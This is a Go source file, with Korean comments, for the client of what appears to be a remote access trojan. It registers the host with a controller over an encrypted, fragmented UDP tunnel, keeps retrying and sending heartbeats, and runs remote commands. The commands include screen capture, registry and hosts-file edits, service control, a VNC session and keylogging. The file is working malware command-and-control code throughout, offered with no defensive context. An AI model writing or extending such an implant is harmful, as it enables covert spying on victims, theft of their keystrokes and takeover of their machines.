package main

import (
	"encoding/base64"
	"log"
	"math/rand"
	"net"
	"strconv"
	"sync"
	"time"

	"rhkwp/protocol"
)

const (
	helloRetryInterval = 3 * time.Second
	helloAttemptTO     = 4 * time.Second
	heartbeatInterval  = 25 * time.Second
	serverAliveTO      = 90 * time.Second
)

type client struct {
	conn   *net.UDPConn
	host   net.IP
	mu     sync.RWMutex
	cipher *protocol.Cipher
	sid    uint16
	seq    uint16
	defrag *protocol.Defrag
}

func txid() uint16 { return uint16(rand.Int()) }

func (c *client) getSession() (uint16, *protocol.Cipher) {
	c.mu.RLock()
	defer c.mu.RUnlock()
	return c.sid, c.cipher
}

func (c *client) setSession(sid uint16, ciph *protocol.Cipher) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.sid = sid
	c.cipher = ciph
}

func (c *client) send(m *protocol.Msg) error {
	sid, ciph := c.getSession()
	if ciph == nil {
		return nil
	}
	plain, err := m.Encode()
	if err != nil {
		return err
	}
	ct, err := ciph.Seal(plain)
	if err != nil {
		return err
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	for _, o := range protocol.FragOffsets(len(ct)) {
		h := protocol.TunHdr{Sid: sid, Seq: c.seq, Idx: o.Idx, Tot: o.Tot}
		c.seq++
		if _, err := c.conn.Write(protocol.FragBuild(txid(), false, h, ct[o.Start:o.Start+o.Len])); err != nil {
			return err
		}
	}
	return nil
}

// hello: 서버가 나중에 켜져도 목록에 뜨도록 무한 재시도
func (c *client) hello() {
	base, err := protocol.BaseKey()
	if err != nil {
		log.Fatal(err)
	}
	for {
		if c.tryHelloOnce(base) {
			return
		}
		log.Printf("register retry in %v", helloRetryInterval)
		time.Sleep(helloRetryInterval)
	}
}

func (c *client) tryHelloOnce(base *protocol.Cipher) bool {
	plain, err := (&protocol.Msg{T: protocol.TReg, Host: hostname()}).Encode()
	if err != nil {
		return false
	}
	ct, err := base.Seal(plain)
	if err != nil {
		return false
	}
	for _, o := range protocol.FragOffsets(len(ct)) {
		h := protocol.TunHdr{Sid: 0, Idx: o.Idx, Tot: o.Tot}
		if _, err := c.conn.Write(protocol.FragBuild(txid(), false, h, ct[o.Start:o.Start+o.Len])); err != nil {
			return false
		}
	}
	pkt := make([]byte, 4096)
	if err := c.conn.SetReadDeadline(time.Now().Add(helloAttemptTO)); err != nil {
		return false
	}
	defrag := protocol.NewDefrag()
	for {
		n, _, err := c.conn.ReadFromUDP(pkt)
		if err != nil {
			return false
		}
		h, frag, err := protocol.FragParse(pkt[:n])
		if err != nil || h.Sid != 0 {
			continue
		}
		raw, ok := defrag.Feed(h, frag)
		if !ok {
			continue
		}
		dec, err := base.Open(raw)
		if err != nil {
			continue
		}
		m := &protocol.Msg{}
		if err := m.Decode(dec); err != nil || m.T != protocol.TSKey {
			continue
		}
		sid, err := strconv.ParseUint(m.SID, 16, 16)
		if err != nil {
			return false
		}
		key, err := base64.StdEncoding.DecodeString(m.K)
		if err != nil {
			return false
		}
		ciph, err := protocol.NewCipher(key)
		if err != nil {
			return false
		}
		c.setSession(uint16(sid), ciph)
		_ = c.conn.SetReadDeadline(time.Time{})
		return true
	}
}

// beatLoop: 세션 유지 하트비트. 서버 재시작 감지는 loop의 read deadline이 담당.
func (c *client) beatLoop(stop <-chan struct{}) {
	tk := time.NewTicker(heartbeatInterval)
	defer tk.Stop()
	for {
		select {
		case <-stop:
			return
		case <-tk.C:
			sid, _ := c.getSession()
			if err := c.send(&protocol.Msg{T: protocol.TBeat, SID: sessionHex(sid)}); err != nil {
				log.Printf("heartbeat: %v", err)
			}
		}
	}
}

func (c *client) loop() error {
	pkt := make([]byte, 4096)
	if err := c.conn.SetReadDeadline(time.Now().Add(serverAliveTO)); err != nil {
		return err
	}
	for {
		n, _, err := c.conn.ReadFromUDP(pkt)
		if err != nil {
			return err
		}
		sid, ciph := c.getSession()
		if ciph == nil {
			continue
		}
		h, frag, err := protocol.FragParse(pkt[:n])
		if err != nil || h.Sid != sid {
			continue
		}
		c.mu.RLock()
		d := c.defrag
		c.mu.RUnlock()
		raw, ok := d.Feed(h, frag)
		if !ok {
			continue
		}
		dec, err := ciph.Open(raw)
		if err != nil {
			continue
		}
		m := &protocol.Msg{}
		if err := m.Decode(dec); err != nil {
			continue
		}
		// 서버 살아있음 확인 → deadline 연장
		_ = c.conn.SetReadDeadline(time.Now().Add(serverAliveTO))
		switch m.T {
		case protocol.TReq:
			go c.dispatch(m)
		case protocol.TInp:
			handleInput(m)
		case protocol.TBeat:
			// 서버 ack, deadline 연장으로 충분
		}
	}
}

func (c *client) dispatch(m *protocol.Msg) {
	ok, data := c.handle(m)
	res := m.Res(m.ID, ok, data)
	sid, _ := c.getSession()
	res.SID = sessionHex(sid)
	if err := c.send(res); err != nil {
		log.Printf("res %s: %v", m.Cmd(), err)
	}
}

func sessionHex(sid uint16) string {
	const hexd = "0123456789abcdef"
	return string([]byte{hexd[sid>>12&0xf], hexd[sid>>8&0xf], hexd[sid>>4&0xf], hexd[sid&0xf]})
}

func (c *client) handle(m *protocol.Msg) (bool, any) {
	switch m.Cmd() {
	case protocol.CmdSysinfo:
		return cmdSysinfo(m.Args())
	case protocol.CmdProcs:
		return cmdProcs(m.Args())
	case protocol.CmdCapture:
		go c.shoot()
		return true, nil
	case protocol.CmdWall:
		return cmdWall(m.Args())
	case protocol.CmdHost:
		return cmdHost(m.Args())
	case protocol.CmdRegRead:
		return cmdRegRead(m.Args())
	case protocol.CmdRegWrite:
		return cmdRegWrite(m.Args())
	case protocol.CmdSvcs:
		return cmdSvcs(m.Args())
	case protocol.CmdSvcCtl:
		return cmdSvcCtl(m.Args())
	case protocol.CmdVNC:
		go c.serveVNC()
		return true, nil
	case protocol.CmdKeylog:
		return c.keylog(m.Args())
	}
	return false, map[string]string{"err": "unknown command"}
}
